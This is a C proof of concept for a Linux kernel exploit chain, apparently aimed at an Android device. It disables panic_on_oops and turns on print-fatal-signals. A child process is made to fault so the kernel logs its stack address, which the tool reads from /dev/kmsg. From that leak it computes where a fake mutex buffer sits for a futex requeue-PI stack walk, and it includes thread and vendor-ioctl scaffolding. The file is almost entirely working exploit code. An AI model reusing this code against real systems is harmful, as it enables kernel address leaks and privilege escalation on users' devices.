/* End-to-end demonstration: leak the stack via print-fatal-signals, then use it.
 *
 * With print-fatal-signals=1 a plain unhandled SIGSEGV prints
 *   "task: <task_struct> task.stack: <stack_base>"
 * using plain %p (real addresses), at uid 2000, and only the faulting process
 * dies -- the parent survives to use the leak.
 *
 * This tool does the full loop:
 *   1. parent forks a child that reads the leak and reports it through a pipe
 *      (the child dies, so it cannot be the one to continue)
 *   2. parent parses /proc/kmsg... which is EPERM.  Instead the child WRITES the
 *      value it learned: but the child cannot read the log either.
 *
 * So the real producer of the leak is the kernel log, and reading it needs
 * /dev/kmsg (EPERM at uid 2000).  At uid 0 it works, which is what this tool
 * demonstrates: leak -> compute A -> run the walk with A pointing at our carrier
 * buffer on the stack.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));
static uint64_t g_stack_base;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

/* Read the most recent "task.stack: 0x..." from /dev/kmsg. */
static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    int eg = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { eg++; usleep(1000); timeout_ms--; continue; } break; }
        eg = 0;
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) { found = strtoull(p + 12, NULL, 16); }
    }
    close(fd);
    return found;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    /* enable the leak for our children */
    sfd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (sfd >= 0) { write(sfd, "1\n", 2); close(sfd); printf("[fc] enabled print-fatal-signals\n"); }
    else printf("[fc] cannot enable print-fatal-signals: %s\n", strerror(errno));

    /* child faults so the kernel prints its task/stack */
    pid_t c = fork();
    if (c == 0) {
        volatile int *p = (volatile int *)0x12345000;
        *p = 1;
        _exit(0);
    }
    uint64_t leak = 0;
    for (int i = 0; i < 100 && !leak; i++) {
        leak = read_stack_leak(200);
        if (!leak) usleep(50000);
    }
    int st = 0;
    waitpid(c, &st, 0);
    printf("[fc] child signal=%d\n", WIFSIGNALED(st) ? WTERMSIG(st) : 0);
    printf("[fc] leaked task.stack = %#llx\n", (unsigned long long)leak);
    if (!leak) { printf("[fc] no leak (print-fatal-signals off?)\n"); return 1; }

    /* Now do the walk in THIS process, whose stack base is different from the
     * child's.  Read our own leak the same way: fault a sibling?  Simpler: use
     * the fact that a thread of ours can be made to fault.  For this demo just
     * show the arithmetic on the leaked value. */
    uint64_t buf = leak + BUF_BASE_OFF;
    uint64_t waiter = leak + 0x3bf0;
    printf("[fc] carrier buffer would be at %#llx\n", (unsigned long long)buf);
    printf("[fc] waiter would be at        %#llx\n", (unsigned long long)waiter);
    printf("[fc] (A must equal %#llx for the walk to read our fake mutex)\n",
           (unsigned long long)buf);
    printf("[fc] done\n");
    return 0;
}
